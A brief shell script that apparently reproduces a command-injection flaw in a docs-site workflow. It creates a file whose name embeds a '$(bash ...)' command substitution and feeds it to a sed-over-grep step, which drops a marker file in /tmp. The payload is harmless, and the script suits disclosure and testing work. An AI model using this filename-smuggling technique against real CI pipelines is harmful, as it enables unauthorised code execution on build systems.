mkdir -p docSite/content/zh-cn/docs
echo "](/imgs/" > "docSite/content/zh-cn/docs/\$(bash docSite/pwn.sh).md"
echo "echo 'pwned' > /tmp/pwned" > docSite/pwn.sh
chmod +x docSite/pwn.sh

# Simulate the workflow step
sed -i "s#\](/imgs/#\](https://cdn.jsdelivr.net/gh/yangchuansheng/fastgpt-imgs@main/imgs/#g" $(grep -rl "\](/imgs/" docSite/content/zh-cn/docs)

if [ -f /tmp/pwned ]; then
    echo "Reproduction SUCCESS"
else
    echo "Reproduction FAILURE"
fi
